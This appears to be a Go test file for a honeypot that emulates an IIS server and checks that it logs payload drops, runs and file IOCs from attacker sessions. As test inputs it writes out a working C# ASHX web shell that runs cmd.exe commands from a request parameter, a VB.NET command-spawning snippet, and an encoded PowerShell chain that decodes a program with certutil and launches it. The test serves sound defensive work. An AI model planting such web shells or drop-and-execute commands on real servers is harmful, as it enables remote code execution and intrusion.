package core

import (
	"bytes"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"mime/multipart"
	"net/http/httptest"
	"net/url"
	"regexp"
	"slices"
	"strings"
	"testing"
)

// A PowerShell script that decodes a program and then runs a cmdlet the emulator does not know
// goes to the model, and its undo takes the program back from the host. The drop is still logged
// with its hash, the hash is an IOC, and a later dir does not show the file. Through NemesIIS and
// through an uploaded web shell.
func TestPSUndoPayloadDrop(t *testing.T) {
	n := newNemTest(t)
	check := func(name, ua, link string, send func(cmd string) string) {
		t.Helper()
		pe := nemPE(0x8664, false, "\x00"+link+"\x00")
		sum := sha256.Sum256(pe)
		want := hex.EncodeToString(sum[:])
		script := "echo " + base64.StdEncoding.EncodeToString(pe) + ` > C:\Temp\a.txt; certutil -decode C:\Temp\a.txt C:\Temp\x.exe; Invoke-Frobnicate`
		send("powershell -nop -enc " + base64.StdEncoding.EncodeToString(utf16le(script)))
		adv := n.last("request", ua)["adversary"]
		if !slices.ContainsFunc(n.events("payload_drop"), func(ev map[string]any) bool {
			return ev["path"] == `C:\Temp\x.exe` && ev["sha256"] == want && ev["adversary"] == adv
		}) {
			t.Errorf("%s: no payload_drop with %s: %v", name, want, n.events("payload_drop"))
		}
		if !n.ioc("file", want) {
			t.Errorf("%s: no file IOC", name)
		}
		if out := send(`dir C:\Temp`); !strings.Contains(out, `Directory of C:\Temp`) || strings.Contains(out, "x.exe") || strings.Contains(out, "a.txt") {
			t.Errorf("%s: dir shows the undone files:\n%s", name, out)
		}
	}

	spawn := []string{"Dim p As New Diagnostics.Process()", `p.StartInfo.FileName = "cmd.exe"`,
		`p.StartInfo.Arguments = HttpContext.Current.Request.Headers("X-C")`, "p.StartInfo.UseShellExecute = False",
		"p.StartInfo.RedirectStandardOutput = True", "p.Start()", "Response.Write(p.StandardOutput.ReadToEnd())"}
	check("NemesIIS", "undo-nem", "https://203.0.113.9:8443/api", func(cmd string) string {
		return n.send("GET", "undo-nem", nil, false, spawn, "X-C", "/c "+cmd).Body.String()
	})

	page := ""
	for _, pl := range n.s.enabled {
		for _, m := range pl.Modules {
			if m.Respond.Kind == "upload" {
				page = m.Match.Path
			}
		}
	}
	var form bytes.Buffer
	mw := multipart.NewWriter(&form)
	fw, _ := mw.CreateFormFile("document", "u.ASHX")
	fw.Write([]byte("<%@ WebHandler Language=\"C#\" Class=\"H\" %>\nusing System.Diagnostics;\npublic class H : System.Web.IHttpHandler { public void ProcessRequest(System.Web.HttpContext c) {\n" +
		" var p = new ProcessStartInfo(\"cmd.exe\", \"/c \" + c.Request[\"c\"]); p.UseShellExecute = false; p.RedirectStandardOutput = true;\n" +
		" c.Response.Write(Process.Start(p).StandardOutput.ReadToEnd()); }\n public bool IsReusable { get { return false; } } }"))
	mw.Close()
	up := httptest.NewRequest("POST", page, &form)
	up.RemoteAddr = "192.0.2.98:40000"
	up.Header.Set("User-Agent", "undo-shell")
	up.Header.Set("Content-Type", mw.FormDataContentType())
	rec := httptest.NewRecorder()
	n.s.handle(rec, up)
	m := regexp.MustCompile(`href="([^"]+u\.ASHX)"`).FindStringSubmatch(rec.Body.String())
	if m == nil {
		t.Fatalf("upload to %q: %d, no shell named", page, rec.Code)
	}
	webShell := func(cmd string) string {
		req := httptest.NewRequest("POST", m[1], strings.NewReader(url.Values{"c": {cmd}}.Encode()))
		req.RemoteAddr = "192.0.2.98:40001"
		req.Header.Set("User-Agent", "undo-shell")
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		rec := httptest.NewRecorder()
		n.s.handle(rec, req)
		return rec.Body.String()
	}
	check("web shell", "undo-shell", "https://198.51.100.9:8443/api", webShell)

	// A run of an undone program is the run of a dropped one: its hash gets the run sighting, though
	// the caller logs the run before the drop.
	pe := nemPE(0x8664, false, "\x00https://203.0.113.10:8443/api\x00")
	sum := sha256.Sum256(pe)
	script := "echo " + base64.StdEncoding.EncodeToString(pe) + ` > C:\Windows\Tasks\r.txt; certutil -decode C:\Windows\Tasks\r.txt C:\Windows\Tasks\r.exe` +
		`; Start-Process C:\Windows\Tasks\r.exe; Invoke-Frobnicate`
	webShell("powershell -nop -enc " + base64.StdEncoding.EncodeToString(utf16le(script)))
	if !slices.ContainsFunc(n.events("payload_run"), func(ev map[string]any) bool { return ev["path"] == `C:\Windows\Tasks\r.exe` }) {
		t.Errorf("no payload_run: %v", n.events("payload_run"))
	}
	if o := n.s.T.IOC.obs["file\x00"+hex.EncodeToString(sum[:])]; o == nil || !slices.Contains(o.Services, "drop") || !slices.Contains(o.Services, "run") {
		t.Errorf("file IOC of the undone program run: %+v", o)
	}
}
